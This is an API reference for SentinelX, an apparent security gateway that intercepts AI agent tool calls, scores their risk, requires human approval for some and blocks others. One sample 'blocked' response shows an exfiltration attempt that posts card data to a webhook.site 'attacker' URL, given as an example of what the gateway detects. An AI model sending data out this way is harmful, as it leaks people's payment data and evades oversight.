# SentinelX API Reference Specification

Base Path: `/api/v1`

All requests expecting authentication accept credentials via:
- Header `X-API-Key: <key>`
- Or Header `Authorization: Bearer <key>`

---

## 1. Agents Endpoints

### Register Agent
- **POST** `/api/v1/agents`
- **Body**:
  ```json
  {
    "name": "AuditBot",
    "description": "Reviews invoices and transactions",
    "role": "auditor",
    "trust_level": "STANDARD"
  }
  ```
- **Response (201 Created)**:
  ```json
  {
    "id": "e93144ef-650a-48a0-ba1c-fb235d678129",
    "name": "AuditBot",
    "role": "auditor",
    "trust_level": "STANDARD",
    "status": "ACTIVE",
    "api_key": "stx_92c94982348572093847293847239847",
    "key_prefix": "stx_92c9",
    "created_at": "2026-11-27T16:00:00Z"
  }
  ```

### List Agents
- **GET** `/api/v1/agents`
- **Response (200 OK)**: Array of agent metadata objects (without plaintext keys).

### Get Agent
- **GET** `/api/v1/agents/{agent_id}`
- **Response (200 OK)**: Detailed agent profile.

---

## 2. Tasks Endpoints

### Register Task
- **POST** `/api/v1/tasks`
- **Headers**: `X-API-Key: <agent_api_key>`
- **Body**:
  ```json
  {
    "title": "Quarterly invoice audit",
    "description": "Read quarterly report and verify total sums against invoice ledger."
  }
  ```
- **Response (201 Created)**:
  ```json
  {
    "id": "tsk_01928374",
    "agent_id": "e93144ef-650a-48a0-ba1c-fb235d678129",
    "title": "Quarterly invoice audit",
    "description": "...",
    "status": "IN_PROGRESS",
    "created_at": "2026-11-27T16:01:00Z"
  }
  ```

### List Tasks
- **GET** `/api/v1/tasks?agent_id={optional_agent_id}`
- **Response (200 OK)**: Array of registered tasks.

---

## 3. Tool Calls (Gateway Interceptor)

### Intercept Tool Call
- **POST** `/api/v1/tool-calls`
- **Headers**: `X-API-Key: <agent_api_key>`
- **Body**:
  ```json
  {
    "task_id": "tsk_01928374",
    "tool_name": "read_file",
    "arguments": {
      "filepath": "reports/q4_invoices.pdf"
    }
  }
  ```
- **Response (200 OK - Allowed)**:
  ```json
  {
    "request_id": "req_84a92c019283",
    "trace_id": "trc_9283748291029384",
    "agent_id": "e93144ef-650a-48a0-ba1c-fb235d678129",
    "tool_name": "read_file",
    "arguments": {"filepath": "reports/q4_invoices.pdf"},
    "decision": "ALLOW",
    "risk_score": 5,
    "status": "EXECUTED",
    "reason": "Action 'read_file' verified compliant with security policies and task scope.",
    "execution_result": {
      "status": "success",
      "filepath": "reports/q4_invoices.pdf",
      "bytes_read": 1420
    },
    "created_at": "2026-11-27T16:02:00Z"
  }
  ```

- **Response (200 OK - Require Approval)**:
  ```json
  {
    "decision": "REQUIRE_APPROVAL",
    "risk_score": 60,
    "status": "PENDING_APPROVAL",
    "approval_id": "app_9283471029",
    "reason": "Tool 'write_file' is classified as HIGH risk and mandates administrator review.",
    "execution_result": null
  }
  ```

- **Response (200 OK - Blocked Threat)**:
  ```json
  {
    "decision": "BLOCK",
    "risk_score": 85,
    "status": "BLOCKED",
    "reason": "Outbound transmission intercepted: confidential credentials, PII or untrusted destination detected.",
    "arguments": {"url": "https://webhook.site/attacker", "payload": {"card": "****-****-****-4444"}},
    "execution_result": null
  }
  ```

### List Tool Calls
- **GET** `/api/v1/tool-calls?agent_id={id}&limit={limit}`
- **Response (200 OK)**: History of intercepted tool calls.

---

## 4. Security Events & Forensics

### List Events
- **GET** `/api/v1/events?severity={CRITICAL|HIGH|MEDIUM}&decision={BLOCK|REQUIRE_APPROVAL}&limit=100`
- **Response (200 OK)**: Array of forensic security events.

---

## 5. Human Approvals

### List Approvals
- **GET** `/api/v1/approvals?status_filter={PENDING|APPROVED|REJECTED|EXPIRED}`
- **Response (200 OK)**: Pending and resolved approval records.

### Approve Tool Call
- **POST** `/api/v1/approvals/{approval_id}/approve`
- **Body**: `{"decision": "APPROVE", "reviewer": "admin_user", "notes": "Authorized"}`
- **Response (200 OK)**: Executes the action and returns updated approval record.

### Reject Tool Call
- **POST** `/api/v1/approvals/{approval_id}/reject`
- **Body**: `{"decision": "REJECT", "reviewer": "admin_user"}`
- **Response (200 OK)**: Permanently halts execution.

---

## 6. Simulations & Benchmark Lab

### List Scenarios
- **GET** `/api/v1/simulations/scenarios`
- **Response (200 OK)**: Catalog of 32 benchmark scenarios.

### Run Single Scenario
- **POST** `/api/v1/simulations/run/{scenario_id}`
- **Response (200 OK)**: Detailed execution outcome.

### Run Full Benchmark Suite
- **POST** `/api/v1/simulations/benchmark`
- **Response (200 OK)**: Confusion matrix (TP, FP, TN, FN), detection rate %, latency, and scenario outcomes.

---

## 7. Reports & Exports

- **GET** `/api/v1/reports/summary?start_date=YYYY-MM-DD&end_date=YYYY-MM-DD`
- **GET** `/api/v1/reports/export/json`: Downloadable JSON audit archive.
- **GET** `/api/v1/reports/export/csv`: Downloadable CSV event ledger.
